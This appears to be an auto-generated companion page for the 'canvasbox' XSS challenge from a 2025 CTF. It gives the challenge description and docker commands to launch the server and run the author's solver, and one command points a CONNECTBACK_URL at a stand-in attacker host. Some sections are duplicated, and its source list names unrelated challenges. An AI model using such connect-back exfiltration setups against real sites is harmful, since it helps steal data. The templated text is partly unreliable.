# canvasbox

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-438022836039FED6`
> Repository: jesusgavancho/my-ctf-challenges
> Original path: challenges/202506_IERAE_CTF_2025/web/canvasbox/README.md
> Source: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202506_IERAE_CTF_2025/web/canvasbox/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** My CTF Challenges
**Difficulty:** 

## Description

The flag is hidden in the canvas. You cannot access it, even with XSS... Challenge: http://{web.host}:{web.port} Admin bot: http://{bot.host}:{bot.port}

## Concept

The flag is hidden in the canvas. You cannot access it, even with XSS... Challenge: http://{web.host}:{web.port} Admin bot: http://{bot.host}:{bot.port}

## Objective

Reproduce the documented solution for canvasbox and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Usage
- Usage (command 2)

## Tools

docker

## Phases

### analysis: Usage

Launch a challenge server: Run the author's solver:

```bash
cd challenge
docker compose up
```

### analysis: Usage (command 2)

Launch a challenge server: Run the author's solver:

```bash
docker run -it --rm \
    -e BOT_BASE_URL=http://localhost:1337 \
    -e CONNECTBACK_URL=http://attacker.example.com \
    -p 8080:8080 --network=host \
    (docker build -q ./solution)
```

## Source

- Repository: `jesusgavancho/my-ctf-challenges`
- Path: `challenges/202506_IERAE_CTF_2025/web/canvasbox/README.md`
- Commit: `325bbde6aaf1b2b2d07f3ddedf734094af81ec94`
- URL: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202506_IERAE_CTF_2025/web/canvasbox/README.md
- Source: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202506_IERAE_CTF_2025/web/warmdown/README.md
- Source: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202511_ICC_TOKYO_2025/web/xsp-leak/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
